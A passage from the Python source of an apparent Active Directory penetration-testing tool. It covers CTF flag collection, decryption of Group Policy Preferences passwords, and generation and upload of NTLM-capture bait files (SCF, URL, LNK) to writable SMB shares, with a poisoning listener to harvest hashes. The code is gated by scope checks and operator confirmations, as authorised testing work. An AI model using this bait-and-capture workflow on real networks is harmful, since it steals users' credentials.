        if unsigned:
            handle.write("\n".join(unsigned) + "\n")
    shell.execute_generate_relay_list(domain)


def run_get_flags(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    secret_kind: str | None = None,
) -> None:
    """Obtain HTB/THM flags via the native aiosmb byte-read path.

    Falls back to the :mod:`remote_exec` cascade only when SMB returns
    ACCESS_DENIED for a candidate Desktop file.
    """
    # Reading files off a host's disk is host work (the ordinary host purpose),
    # asked before the clock sync or any read.
    if not pdc_share_host_in_scope(
        shell, domain, surface="flag_collection", what="Flag collection"
    ):
        return
    # Best-effort clock sync — Kerberos byte-reads need it; the call is
    # idempotent and harmless when the clock is already aligned.
    try:
        shell.do_sync_clock_with_pdc(domain)
    except Exception:  # noqa: BLE001
        pass

    pdc_hostname = shell.domains_data[domain].get("pdc_hostname") or ""
    pdc_fqdn = (
        pdc_hostname + "." + domain
        if pdc_hostname
        else (shell.domains_data[domain].get("pdc") or domain)
    )

    from adscan_internal.cli.flags import execute_get_flags
    from adscan_internal.rich_output import mark_sensitive

    marked_domain = mark_sensitive(domain, "domain")
    print_info(f"Obtaining flags from domain {marked_domain}")
    execute_get_flags(
        shell,
        domain=domain,
        host=pdc_fqdn,
        username=username,
        password=password,
        secret_kind=secret_kind,
    )


_GPP_WALKER_DESCRIPTION = (
    "Walks SYSVOL + NETLOGON + FRS staging shares (Replication, "
    "SYSVOL_DFSR, NtFrs) on every DC of the domain. Decrypts GPP cpassword "
    "entries via the Microsoft static AES-256 key (no impacket subprocess) "
    "and parses Registry.xml DefaultPassword for autologon credentials."
)


def _gpp_confirm_context(shell: Any, *, domain: str) -> dict[str, str]:
    """Common context block for the GPP confirm panels.

    Surfaces the actual scope the native walker will use — multi-DC,
    multi-share — so the operator sees what is about to be queried, not
    the legacy NetExec module label.
    """
    from adscan_internal.rich_output import mark_sensitive

    auth_type = shell.domains_data[domain]["auth"]
    session_type_display = {
        "unauth": "Null Session (Unauthenticated)",
        "auth": "Authenticated Session",
        "pwned": "Administrative Session",
        "with_users": "With Users",
    }.get(auth_type, auth_type.capitalize())

    targets = _resolve_dc_targets_for_gpp(shell, domain)
    pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")
    targets_display = (
        ", ".join(mark_sensitive(t, "ip") for t in targets) if targets else pdc
    )

    return {
        "Domain": mark_sensitive(domain, "domain"),
        "Targets": targets_display,
        "Shares": "SYSVOL, NETLOGON, Replication, SYSVOL_DFSR, NtFrs",
        "Session Type": session_type_display,
        "Engine": "native_gpp_walker (cpassword + autologon)",
    }


def run_ask_for_smb_gpp(shell: Any, *, domain: str) -> None:
    """Prompt user to search for Group Policy Preferences files.

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Domain name.
    """
    from adscan_internal.rich_output import confirm_operation
    from adscan_internal.services.scan_phases import subphase_is_enabled
    from adscan_internal.services.scan_policy_notice import announce_phase_skip

    if not subphase_is_enabled(shell, "quick_credential_wins", "gpp_autologin"):
        announce_phase_skip(
            shell,
            "quick_credential_wins",
            label="GPP autologin search",
            subphase_id="gpp_autologin",
        )
        return

    if shell.auto:
        run_gpp_autologin(shell, target_domain=domain)
        return

    if _prompt_events.ask_as("smb.run_ask_for_smb_gpp", confirm_operation)(
        operation_name="GPP Credential Hunt",
        description=_GPP_WALKER_DESCRIPTION,
        context=_gpp_confirm_context(shell, domain=domain),
    ):
        run_gpp_autologin(shell, target_domain=domain)


def run_ask_for_smb_gpp_autologin(shell: Any, *, domain: str) -> None:
    """Prompt user to run the native GPP autologon walker."""
    from adscan_internal.rich_output import confirm_operation
    from adscan_internal.services.scan_phases import (
        phase_is_enabled,
        subphase_is_enabled,
    )

    from adscan_internal.services.scan_policy_notice import announce_phase_skip

    if not phase_is_enabled(shell, "quick_credential_wins"):
        announce_phase_skip(
            shell,
            "quick_credential_wins",
            label="GPP autologin search",
            subphase_id="gpp_autologin",
            config_line=False,
        )
        return
    if not subphase_is_enabled(shell, "quick_credential_wins", "gpp_autologin"):
        announce_phase_skip(
            shell,
            "quick_credential_wins",
            label="GPP autologin search",
            subphase_id="gpp_autologin",
        )
        return

    if shell.auto:
        run_gpp_autologin(shell, target_domain=domain)
        return

    if _prompt_events.ask_as("smb.run_ask_for_smb_gpp_autologin", confirm_operation)(
        operation_name="GPP Autologon Hunt",
        description=_GPP_WALKER_DESCRIPTION,
        context=_gpp_confirm_context(shell, domain=domain),
    ):
        run_gpp_autologin(shell, target_domain=domain)


def run_ask_for_smb_gpp_passwords(shell: Any, *, domain: str) -> None:
    """Prompt user to run the native GPP cpassword walker."""
    from adscan_internal.rich_output import confirm_operation
    from adscan_internal.services.scan_phases import (
        phase_is_enabled,
        subphase_is_enabled,
    )

    from adscan_internal.services.scan_policy_notice import announce_phase_skip

    if not phase_is_enabled(shell, "quick_credential_wins"):
        announce_phase_skip(
            shell,
            "quick_credential_wins",
            label="GPP password search",
            subphase_id="gpp_passwords",
            config_line=False,
        )
        return
    if not subphase_is_enabled(shell, "quick_credential_wins", "gpp_passwords"):
        announce_phase_skip(
            shell,
            "quick_credential_wins",
            label="GPP password search",
            subphase_id="gpp_passwords",
        )
        return

    if shell.auto:
        run_gpp_passwords(shell, target_domain=domain)
        return

    if _prompt_events.ask_as("smb.run_ask_for_smb_gpp_passwords", confirm_operation)(
        operation_name="GPP cpassword Hunt",
        description=_GPP_WALKER_DESCRIPTION,
        context=_gpp_confirm_context(shell, domain=domain),
    ):
        run_gpp_passwords(shell, target_domain=domain)


def run_gpp_passwords_share(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    share: str,
) -> None:
    """Enumerate GPP passwords on a specific share using Impacket Get-GPPPassword.py."""
    if username == "null":
        auth = shell.build_auth_impacket("", "", domain)
    else:
        auth = shell.build_auth_impacket(username, password, domain)

    if not shell.impacket_scripts_dir:
        print_error(
            "Impacket scripts directory not configured. Please ensure Impacket is installed via 'adscan install'."
        )
        return

    gpp_path = os.path.join(shell.impacket_scripts_dir, "Get-GPPPassword.py")
    if not os.path.isfile(gpp_path) or not os.access(gpp_path, os.X_OK):
        print_error(
            f"Get-GPPPassword.py not found or not executable in {shell.impacket_scripts_dir}. Please check Impacket installation."
        )
        return

    marked_share = mark_sensitive(share, "service")
    marked_domain = mark_sensitive(domain, "domain")
    command = f"{gpp_path} {auth} -share {marked_share}"

    print_info(
        f"Searching for Groups XML files in share {marked_share} of domain {marked_domain}"
    )

    try:
        completed_process = run_raw_impacket_command(
            command,
            script_name="Get-GPPPassword.py",
            timeout=300,
            command_runner=RunCommandAdapter(shell.run_command),
        )
        if completed_process is None:
            print_error("Error executing Get-GPPPassword.py.")
            return
    except Exception as e:  # pylint: disable=broad-except
        telemetry.capture_exception(e)
        print_error("Error executing Get-GPPPassword.py.")
        print_exception(show_locals=False, exception=e)
        return

    output = completed_process.stdout or ""
    lines = output.splitlines()

    # Parse GPP credential entries
    entries: list[dict[str, str]] = []
    for idx, line in enumerate(lines):
        if "found a groups xml file" in line.lower():
            entry: dict[str, str] = {}
            # Parse subsequent lines for key: value
            for subline in lines[idx + 1 :]:
                if ":" not in subline:
                    break
                # Remove any leading log prefix "[*]" and whitespace
                cleaned = re.sub(r"^\[\*\]\s*", "", subline).strip()
                key, val = cleaned.split(":", 1)
                entry[key.strip()] = val.strip()
            if "userName" in entry and "password" in entry:
                entries.append(entry)

    if not entries:
        marked_share = mark_sensitive(share, "service")
        marked_domain = mark_sensitive(domain, "domain")
        print_info(
            f"No Groups XML files found in share {marked_share} of domain {marked_domain}"
        )
    else:
        # Display found credentials in a Rich table
        table = Table(
            title=f"[bold cyan]GPP Credentials found in {share} share[/bold cyan]",
            header_style="bold magenta",
            box=rich.box.SIMPLE,
        )
        table.add_column("Domain", style="cyan")
        table.add_column("User", style="magenta")
        table.add_column("Password", style="green")

        for entry in entries:
            full_user = entry["userName"]
            # Split domain and username from userName
            parts = full_user.rsplit("\\", 1)
            if len(parts) == 2:
                dom, usr = parts
            else:
                dom = domain
                usr = full_user
            pwd = entry.get("password", "")
            marked_dom = mark_sensitive(dom, "domain")
            marked_usr = mark_sensitive(usr, "user")
            marked_pwd = mark_sensitive(pwd, "password")
            table.add_row(marked_dom, marked_usr, marked_pwd)
            # Store credential
            shell.add_credential(dom, usr, pwd, credential_origin="gpppassword")

        print_panel_with_table(table, border_style=BRAND_COLORS["info"])

    if completed_process.returncode != 0:
        error_msg = (
            completed_process.stderr.strip()
            if completed_process.stderr
            else "Details not available"
        )
        print_error(f"Error executing Get-GPPPassword.py: {error_msg}")


def run_smbclient_upload(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    username: str,
    password: str,
    hosts: list[str],
) -> None:
    """Upload generated NTLM capture files to writable SMB shares using smbclient."""
    from adscan_internal.services import ExploitationService

    workspace_cwd = shell._get_workspace_cwd()
    smb_log_dir = domain_path(
        workspace_cwd, shell.domains_dir, domain, shell.smb_dir, "smb_log"
    )
    smb_log_dir_rel = domain_relpath(
        shell.domains_dir, domain, shell.smb_dir, "smb_log"
    )
    if not os.path.exists(smb_log_dir):
        print_error(f"Directory {smb_log_dir_rel} not found")
        return

    service = ExploitationService()
    poisoning_started = False
    hosts = _smb_hosts_in_scope(
        shell,
        hosts,
        domain=domain,
        surface="smb_share_upload",
        what="SMB share upload",
    )

    upload_gate = host_contact_gate(
        shell,
        hosts,
        surface="smb_share_upload",
        what="SMB share upload",
        domain=str(domain or "").strip() or None,
    )
    # Iterate over each host
    for host in hosts:
        # Asked again right before anything is written to this host.
        if not upload_gate.admits(host):
            continue
        marked_host = mark_sensitive(host, "hostname")
        print_info(f"Processing host: {marked_host}")
        # Iterate over each share for the current host
        for share in shares:
            marked_share = mark_sensitive(share, "service")
            print_info(f"Uploading files to share {marked_share}")

            result = service.smb.upload_files_to_share(
                host=host,
                share=share,
                username=username,
                password=password,
                files_dir=smb_log_dir,
                scan_id=None,
            )

            if result.success:
                marked_share = mark_sensitive(share, "service")
                marked_host = mark_sensitive(host, "hostname")
                print_success(
                    f"Files uploaded successfully to {marked_share} on {marked_host}"
                )
                # Start the native poisoning suite on first successful upload so that
                # whoever opens the lured file authenticates back to our SMB capture.
                if not poisoning_started:
                    shell.do_poisoning("")
                    poisoning_started = True
            else:
                marked_share = mark_sensitive(share, "service")
                marked_host = mark_sensitive(host, "hostname")
                error_msg = result.error_message or "Details not available"
                print_error(
                    f"Error uploading files to {marked_share} on {marked_host}: {error_msg}"
                )


def run_ntlm_theft(
    shell: Any,
    *,
    domain: str,
    completion_event: threading.Event | None = None,
) -> None:
    """Generate NTLM theft files using the service layer.

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Domain name for NTLM theft operation.
        completion_event: Optional threading event to signal when generation completes.
    """
    from adscan_internal.services import ExploitationService

    # The bait is opened later by an unknown host, so there is no target to route
    # toward: use the untargeted ladder (declared callback address, then the
    # interface-derived one). No startup interface is required for a session that
    # declared one with 'set listener-ip'.
    from adscan_internal.services.listener_ip import (  # noqa: PLC0415
        resolve_untargeted_listener_ip,
    )

    listener_selection = resolve_untargeted_listener_ip(shell)
    if not listener_selection.resolved:
        print_error(
            listener_selection.failure_message(
                subject="whoever opens the generated files"
            )
        )
        if completion_event:
            completion_event.set()
        return

    # Import TOOLS_INSTALL_DIR from CLI tooling helpers
    from adscan_internal.cli.tools_env import TOOLS_INSTALL_DIR

    ntlm_theft_path = os.path.join(TOOLS_INSTALL_DIR, "ntlm_theft", "ntlm_theft.py")
    workspace_cwd = shell._get_workspace_cwd()
    output_log_dir = domain_path(
        workspace_cwd, shell.domains_dir, domain, shell.smb_dir, "smb_log"
    )
    output_log_dir_rel = domain_relpath(
        shell.domains_dir, domain, shell.smb_dir, "smb_log"
    )

    print_info("Generating files for NTLM capture")

    service = ExploitationService()
    result = service.smb.generate_ntlm_theft_files(
        ntlm_theft_path=ntlm_theft_path,
        capture_ip=str(listener_selection.ip),
        output_dir=output_log_dir,
        scan_id=None,
    )

    if result.success:
        print_success(f"Files generated successfully in {output_log_dir_rel}")
    else:
        error_msg = result.error_message or "Details not available"
        print_error(f"Error generating files with ntlm_theft: {error_msg}")

    if completion_event:
        completion_event.set()


def run_ask_for_smb_shares_write(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    username: str,
    password: str,
    hosts: list[str],
) -> None:
    """Prompt user to upload NTLM capture files to writable shares.

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Domain name.
        shares: List of share names to upload to.
        username: Username for authentication.
        password: Password for authentication.
        hosts: List of hostnames/IPs to upload to.
    """
    import threading
    from adscan_internal.rich_output import confirm_operation

    pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")
    num_shares = len(shares) if isinstance(shares, list) else "Multiple"
    share_list = (
        ", ".join(shares[:3])
        if isinstance(shares, list) and len(shares) <= 3
        else f"{num_shares} shares"
    )

    if _prompt_events.ask_as("smb.run_ask_for_smb_shares_write", confirm_operation)(
        operation_name="Upload NTLM Capture Files",
        description="Uploads malicious files to writable shares to capture NTLM hashes",
        context={
            "Domain": domain,
            "PDC": pdc,
            "Username": username,
            "Target Shares": share_list,
            "Files": "NTLM theft payloads (SCF, URL, LNK)",
            "Capture IP": shell.myip if shell.myip else "N/A",
        },
        default=True,
        icon="📤",
        show_panel=True,
    ):
        # Create an event to signal when ntlm_theft finishes
        ntlm_completed = threading.Event()

        def process_uploads():
            # Wait for ntlm_theft to finish before continuing
            ntlm_completed.wait()
            run_smbclient_upload(
                shell,
                domain=domain,
                shares=shares,
                username=username,
                password=password,
                hosts=hosts,
            )

        # Start ntlm_theft with the event
        run_ntlm_theft(shell, domain=domain, completion_event=ntlm_completed)
        # Start smbclient in another thread that waits for the signal
        upload_thread = threading.Thread(target=process_uploads, daemon=True)
        upload_thread.start()


def _graph_acl_implies_read(view: Any) -> bool:
    """True when the graph ACL records any READ/WRITE/FULL_CONTROL permission.

    Used to surface unverified single-layer leads: one permission layer grants
    read to some principal but the collector could not intersect it with the
    other (``share_acl_only``: the share ACL read, NTFS not verified;
    ``folder_acl_only``: the root folder's NTFS DACL read, share permissions
    not read).
    """
    graph_acl = getattr(view, "graph_acl", None)
    if graph_acl is None:
        return False
    for principal in getattr(graph_acl, "principals", []) or []:
        perms = getattr(principal, "permissions", []) or []
        if any(p in ("READ", "WRITE", "FULL_CONTROL") for p in perms):
            return True
    return False


def _offer_share_credential_hunt(
    shell: Any,
    *,
    domain: str,
    username: str,
    credential: str,
    view_set: Any,
) -> None:
    """Offer credential hunt (share reader + share-secret review) when readable/writable shares exist.

    Central hook called after every native share enumeration so all paths
    (authenticated, null session, guest, attack-path followup) get the same
    post-enum credential-search UX that the legacy nxc path provided via
    ``execute_netexec_shares``.
    """
    if view_set is None:
        return
    host = getattr(view_set, "host", "") or ""
    views = getattr(view_set, "views", []) or []

    readable_names: list[str] = []
    share_map_entry: dict[str, str] = {}
    ntfs_unverified: list[str] = []  # graph-only leads, NTFS-unverified
    for v in views:
        is_write = any(
            p in getattr(v, "live_permissions", [])
            for p in ("WRITE", "WRITE_DAC", "FULL_CONTROL")
        )
        is_read = getattr(v, "is_readable_live", False)
        # Hunting needs effective READ. Live access IS effective access (the
        # operator's own token already passed share ∩ NTFS), so a live read is
        # always a confirmed candidate. For shares with no live signal we fall
        # back to the collector's graph verification: only ``ntfs_computed``
        # graph reads are treated as confirmed; ``share_acl_only`` graph reads
        # are a real lead but NTFS-unverified, so we deprioritize and flag
        # them rather than treat them as confirmed.
        graph_confirms_read = (
            not is_read
            and not is_write
            and getattr(v, "is_graph_ntfs_verified", False)
            and getattr(v, "has_graph", False)
        )
        if is_read or is_write:
            readable_names.append(v.name)
            # Store the full permission picture so the share download
            # selector (which filters on "read") doesn't skip shares that
            # are only writable — WRITE access implies READ on Windows.
            if is_read and is_write:
                share_map_entry[v.name] = "READ_WRITE"
            elif is_write:
                share_map_entry[v.name] = "READ_WRITE"  # WRITE implies READ
            else:
                share_map_entry[v.name] = "READ"
        elif graph_confirms_read:
            readable_names.append(v.name)
            share_map_entry[v.name] = "READ"
        elif (
            getattr(v, "has_graph", False)
            and not getattr(v, "is_graph_ntfs_verified", False)
            and _graph_acl_implies_read(v)
        ):
            # Share-ACL grants read but the NTFS folder ACL was not verified —
            # keep it as a deprioritized, flagged lead (not a confirmed read).
            ntfs_unverified.append(v.name)

    if ntfs_unverified:
        print_warning(
            "Unverified share lead(s) on "
            f"{mark_sensitive(host, 'hostname')} (one permission layer grants read "
            "but the share and folder permissions were not both read, so effective "
            "access may be lower): "
            + ", ".join(mark_sensitive(n, "text") for n in ntfs_unverified)
        )

    # Loot (READ) and bait (WRITE) are independent post-enum opportunities. Both
    # are slow and intrusive in different ways (loot is 4 sequential phases;
    # bait writes a file and waits for a victim), so the operator chooses WHICH
    # actions to run AND in WHAT ORDER through a single ordered action menu —
    # full control over one action, both in any order, or neither. The
    # individual executors below are reused unchanged.
    ask = getattr(shell, "ask_for_smb_shares_read", None)
    can_hunt = bool(readable_names) and callable(ask)
    has_writable = any(
        getattr(v, "is_writable_live", False) and getattr(v, "name", "")
        for v in views
    )

    action_hunt = "Search readable shares for credentials"
    action_bait = "Drop NTLMv2 capture bait on writable shares"

    # Each action is its own scan-policy check: the readable-share credential
    # hunt (``module:share_credential_hunt``) and the writable-share bait
    # (``module:writeshare_bait``). One switched off is never offered and its
    # refusal is explained once.
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_check_runner,
    )

    available_actions: list[str] = []
    if can_hunt and gate_check_runner(shell, "module:share_credential_hunt"):
        available_actions.append(action_hunt)
    if has_writable and gate_check_runner(shell, "module:writeshare_bait"):
        available_actions.append(action_bait)

    if not available_actions:
        return

    def _run_hunt() -> None:
        ask(
            domain,
            readable_names,
            username,
            credential,
            [host],
            share_map={host: share_map_entry},
        )

    def _run_bait() -> None:
        # The bait executor itself auto-skips in non-interactive mode (defense
        # in depth) — it will NEVER drop a file or block in ``adscan ci`` even
        # if the CI default order includes this action.
        _offer_ntlmv2_share_drop_capture(
            shell,
            domain=domain,
            username=username,
            credential=credential,
            host=host,
            views=views,
        )

    runners = {action_hunt: _run_hunt, action_bait: _run_bait}

    # CI auto-resolve order: loot (READ, read-only) first, bait (WRITE) second.
    # Loot is safe to auto-run unattended; the bait executor still no-ops in CI.
    default_order = [action_hunt, action_bait]
    chosen = _prompt_events.ask_as("smb.offer_share_credential_hunt", questionary_ordered_selection)(
        title=(
            f"Post-enum share actions on {mark_sensitive(host, 'hostname')} — "
            "pick actions in the order to run them"
        ),
        options=available_actions,
        default_order=default_order,
        shell=shell,
    )

    for action in chosen:
        runner = runners.get(action)
        if runner is not None:
            runner()


def _ntlm_bait_writable_share_views(views: Any) -> list[Any]:
    """Return the live, MxAc-verified writable share views (dedup by name)."""
    writable: list[Any] = []
    seen: set[str] = set()
    for v in views or []:
        name = str(getattr(v, "name", "") or "").strip()
        if not name or not getattr(v, "is_writable_live", False):
            continue
        if name in seen:
            continue
        seen.add(name)
        writable.append(v)
    return writable


#: Folder-name substrings that strongly suggest a "users browse here / drop here"
#: location. Used ONLY to PRE-SELECT (never to filter) in the audit interactive
#: flow — the operator can always change the selection. Case-insensitive.
_NTLM_BAIT_BROWSE_HINT_TOKENS = (
    "transfer",
    "incoming",
    "inbound",
    "upload",
    "uploads",
    "public",
    "shared",
    "dropbox",
    "drop",
    "scans",
    "scan",
    "it",
    "exchange",
    "temp",
    "tmp",
    "pub",
    "data",
)


def _ntlm_bait_target_label(share: str, directory_path: str) -> str:
    """Human label for a (share, folder) drop target — ``share`` or ``share\\dir``."""
    rel = str(directory_path or "").strip().strip("\\")
    return f"{share}\\{rel}" if rel else f"{share}\\  (root)"


def _ntlm_bait_is_browse_likely(directory_path: str) -> bool:
    """True when the folder name matches a browse-likely heuristic token.

    The share root ("") is NOT browse-likely by this heuristic (users open a
    sub-folder, not the share root) — so audit leaves root unselected by default.
    """
    rel = str(directory_path or "").strip().strip("\\")
    if not rel:
        return False
    leaf = rel.rsplit("\\", 1)[-1].lower()
    return any(token in leaf for token in _NTLM_BAIT_BROWSE_HINT_TOKENS)


def _enumerate_ntlm_bait_targets(
    *,
    writable_share_names: list[str],
    target_host: str,
    creds: dict[str, Any],
    domain: str,
) -> tuple[list[Any], str | None]:
    """Enumerate writable (share, folder) drop targets across writable shares.

    Granular per-folder enumeration (Part 1): for each writable share, MxAc-walk
    its directory tree (bounded depth + folder cap, read-only) and collect the
    folders — including the root — where the current token has effective WRITE.

    Returns ``(targets, auth_error)``. ``targets`` is a list of ``DropTarget``
    (share, directory_path). ``auth_error`` is the raw auth-error string (e.g.
    an NTStatus like ``NTStatus.ACCOUNT_LOCKED_OUT`` / ``STATUS_LOGON_FAILURE``)
    the FIRST time a share's probe connection is classified as an authentication
    failure by :func:`classify_sweep_auth_error`, or ``None`` when every probed
    share authenticated cleanly. Authentication happens once per SMB session
    (session-setup, before tree-connect) — a credential that fails to auth on
    one share on this host WILL fail identically on every other share on the
    SAME host, so the loop stops at the first classified failure instead of
    hammering the DC with the same dead credential once per remaining share
    (the exact pattern that re-asserted a domain lockout in a real audit).
    """
    from adscan_internal.services.post_exploitation.ntlmv2_share_capture_service import (  # noqa: PLC0415
        DropTarget,
    )
    from adscan_internal.services.smb_effective_access_service import (  # noqa: PLC0415
        enumerate_writable_directories,
    )
    from adscan_internal.services.sweep_credential import (  # noqa: PLC0415
        SweepAuthOutcome,
        classify_sweep_auth_error,
    )

    username = str(creds.get("username") or "").strip()
    password = creds.get("nt_hash") or creds.get("password") or ""
    nt_hash = str(creds.get("nt_hash") or "") or None
    auth_domain = str(creds.get("auth_domain") or domain or "").strip()

    targets: list[Any] = []
    for share in writable_share_names:
        try:
            enumeration = enumerate_writable_directories(
                host=target_host,
                share=share,
                username=username or None,
                password=password if isinstance(password, str) else None,
                nt_hash=nt_hash,
                auth_domain=auth_domain or None,
                domain=domain,
            )
        except Exception as exc:  # noqa: BLE001 — enumeration must never break the offer
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            outcome = classify_sweep_auth_error(str(exc))
            if outcome in (SweepAuthOutcome.LOCKED_OUT, SweepAuthOutcome.LOGON_FAILURE):
                print_warning(
                    "[!] Authentication failed enumerating "
                    f"{mark_sensitive(share, 'share')} on "
                    f"{mark_sensitive(target_host, 'hostname')}: {exc}. Stopping "
                    "further share probes on this host with this credential."
                )
                return targets, str(exc)
            print_info_debug(
                f"ntlmv2-share-capture: writable-folder enumeration failed on "
                f"{mark_sensitive(share, 'share')}: {exc}. Falling back to root drop."
            )
            targets.append(DropTarget(share=share, directory_path=""))
            continue

        if enumeration.hit_cap and enumeration.skipped:
            print_warning(
                f"[~] Folder enumeration on {mark_sensitive(share, 'share')} hit the "
                f"safety cap — {len(enumeration.skipped)} folder(s) were NOT probed "
                "for write access and are excluded from targeting."
            )

        if not enumeration.succeeded and enumeration.error_message:
            outcome = classify_sweep_auth_error(enumeration.error_message)
            if outcome in (SweepAuthOutcome.LOCKED_OUT, SweepAuthOutcome.LOGON_FAILURE):
                print_warning(
                    "[!] Authentication failed enumerating "
                    f"{mark_sensitive(share, 'share')} on "
                    f"{mark_sensitive(target_host, 'hostname')}: "
                    f"{enumeration.error_message}. Stopping further share probes "
                    "on this host with this credential."
                )
                return targets, enumeration.error_message

        if enumeration.writable_paths:
            for rel in enumeration.writable_paths:
                targets.append(DropTarget(share=share, directory_path=rel))
        elif not enumeration.succeeded:
            # MxAc undetermined for a NON-auth reason (transport hiccup, MxAc
            # unsupported, parse failure) — the share itself was already gated
            # as writable upstream, so keep the root as a target (the upload is
            # the test).
            targets.append(DropTarget(share=share, directory_path=""))
    return targets, None


def _render_ntlm_bait_targets_panel(targets: list[Any], target_host: str) -> None:
    """Premium panel listing the writable (share, folder) drop candidates.

    Solves operator visibility of the browse-likely sub-folder (e.g. ``transfer``):
    every writable folder is shown explicitly with its write-confirmed marker, so
    the operator sees WHY a sub-folder is a better drop site than the root.
    """
    lines = [
        "[bold]Writable drop candidates[/bold] (SMB2 MxAc effective WRITE confirmed)",
        f"[dim]Host[/dim] {mark_sensitive(target_host, 'hostname')}",
        "",
    ]
    for tgt in targets:
        label = _ntlm_bait_target_label(tgt.share, tgt.directory_path)
        hint = (
            "  [cyan](browse-likely)[/cyan]"
            if _ntlm_bait_is_browse_likely(tgt.directory_path)
            else ""
        )
        lines.append(f"  [green]>[/green] {mark_sensitive(label, 'path')}{hint}")
    print_panel(
        "\n".join(lines),
        title="[bold]NTLM Share-Drop Capture[/bold] [cyan]writable folders[/cyan]",
        title_align="left",
        border_style="cyan",
    )


def run_ntlmv2_capture_for_writable_shares(
    shell: Any,
    *,
    domain: str,
    host: str,
    writable_share_names: Any,
    username: str,
    credential: str,
) -> str | None:
    """Single-source NTLMv2 share-drop capture core — name-driven, no ShareViews.

    This is the canonical capture implementation reused by both the live
    interactive flow (called via :func:`_offer_ntlmv2_share_drop_capture` after
    reducing ``ShareView`` objects to names) and the SMB Share Exposure scan
    phase (which already has writable share names from the collector, without
    needing ``ShareView`` objects).

    Gating:
    * **listener IP** must resolve (a declared ``myip``, else the interface
      ``myip``, via ``resolve_untargeted_listener_ip``) — no listener, no capture.
    * **target host** must be a non-empty string.
    * **Automatic** (the scan policy's ``writeshare_bait`` setting, the Lab /
      CTF default): drop in ALL writable folders. Interactive presents them with
      ALL pre-selected (operator can trim); non-interactive (CI) auto-selects ALL
      with no prompt — this is what makes the htb-regression CI solve Breach
      autonomously.
    * **Ask** (the real-environment default): interactive presents the writable
      folders with the browse-likely ones (``transfer``, ``upload``, ...)
      pre-selected and root + others left unselected; the operator decides.
      Non-interactive: SKIP entirely — never drop unattended on a real client.

    Args:
        shell: The active ``PentestShell`` (or equivalent namespace); must have
            ``myip`` and ``auto`` attributes and its scan policy.
        domain: Target AD domain (used for Kerberos realm + credential dict).
        host: Target host name or IP (SMB connection + bait destination).
        writable_share_names: Iterable of share names confirmed writable. Empty
            or blank names are silently skipped; an empty result returns early.
        username: Authenticating username.
        credential: Password or NT hash for the authenticating principal.

    Returns:
        The raw auth-error string (e.g. an NTStatus) the FIRST time this host's
        SMB session-setup is classified as an authentication failure
        (``ACCOUNT_LOCKED_OUT`` / ``LOGON_FAILURE``), or ``None`` when no
        classified authentication failure was observed — including every early
        gate/skip/decline path, where no live SMB auth was even attempted.
        Callers feed this into a shared :class:`SweepLockoutGuard` so a
        multi-host sweep stops on a dead credential instead of re-asserting a
        lockout host by host.
    """
    writable_share_names = [str(n).strip() for n in (writable_share_names or []) if str(n).strip()]
    if not writable_share_names:
        return None
    # Engagement scope before the listener is resolved or any bait is planted:
    # nothing is written to a share of an excluded host.
    prepare_targets_for_scope(shell, [host], domain=str(domain or "").strip() or None)
    if not require_host_in_scope(
        shell,
        host=host,
        surface="writable_share_capture",
        what="Writable-share capture",
        domain=str(domain or "").strip() or None,
    ):
        return None

    # Same question the 'capture_ntlm_share_drop' command asks, so the offer
    # and the execution can never disagree about whether a listener exists.
    from adscan_internal.services.listener_ip import (  # noqa: PLC0415
        resolve_untargeted_listener_ip,
    )

    listener_selection = resolve_untargeted_listener_ip(shell)
    if not listener_selection.resolved:
        print_info_debug(
            "ntlmv2-share-capture: writable share(s) found; skipping the bait "
            "offer. "
            + listener_selection.failure_message(subject="whoever opens the bait file")
        )
        return None
    listener_ip = str(listener_selection.ip)

    target_host = str(host or "").strip()
    if not target_host:
        print_info_debug(
            "ntlmv2-share-capture: writable share(s) found but no target host; "
            "skipping the bait offer."
        )
        return None

    # The scan policy's writable-share bait setting: automatic plants on every
    # writable folder; ask confirms first and never plants unattended.
    plants_automatically = (
        policy_settings.policy_setting(shell, policy_settings.WRITESHARE_BAIT)
        == policy_settings.WRITESHARE_BAIT_AUTOMATIC
    )
    non_interactive = is_non_interactive(shell)

    # Audit + non-interactive: never drop bait unattended on a real client.
    if not plants_automatically and non_interactive:
        print_info_debug(
            "ntlmv2-share-capture: audit + non-interactive session; skipping the "
            "bait offer (never drop unattended on a real client)."
        )
        return None

    creds = {
        "username": str(username or "").strip(),
        "password": str(credential or "").strip(),
        "auth_domain": domain,
    }

    from adscan_internal.rich_output import confirm_ask  # noqa: PLC0415

    # Confirm INTENT before any folder enumeration. A decline does ZERO
    # enumeration — the writable-folder MxAc walk (the only live work this step
    # does; the writable SHARES already come from the Phase 2 collector) runs
    # only once the operator commits to dropping bait. Type-aware default: CTF
    # defaults to YES (autonomy — htb-regression auto-proceeds and the
    # non-interactive confirm resolves to this default → auto-all), audit
    # defaults to NO (explicit opt-in on a real client). Audit + non-interactive
    # already returned above, so this confirm is interactive-audit or any CTF.
    if not _prompt_events.ask_as("smb.run_ntlmv2_capture_for_writable_shares.drop_ntlm_capture_bait", confirm_ask)(
        "Drop an NTLM-capture bait on the writable share(s) to harvest hashes "
        "when a privileged user browses them? Writable folders will then be "
        "enumerated (SMB2 MxAc) to choose drop targets.",
        default=plants_automatically,
    ):
        return None

    # ── Part 1: enumerate writable folders (root + sub-folders) per share ────
    print_info(
        "[*] Enumerating writable folders (SMB2 MxAc, read-only) in "
        f"{len(writable_share_names)} writable share(s) on "
        f"{mark_sensitive(target_host, 'hostname')}."
    )
    targets, auth_error = _enumerate_ntlm_bait_targets(
        writable_share_names=writable_share_names,
        target_host=target_host,
        creds=creds,
        domain=domain,
    )
    if auth_error:
        # A classified auth failure was observed enumerating this host — never
        # proceed to drop bait (another live SMB auth attempt) with a credential
        # just seen failing/locked out.
        return auth_error
    if not targets:
        print_info(
            "[~] No writable folders confirmed for the current credentials — "
            "NTLM share-drop capture skipped."
        )
        return None

    from adscan_internal.rich_output import (  # noqa: PLC0415
        questionary_checkbox_values,
    )
    from adscan_internal.services.post_exploitation.ntlmv2_share_capture_service import (  # noqa: PLC0415
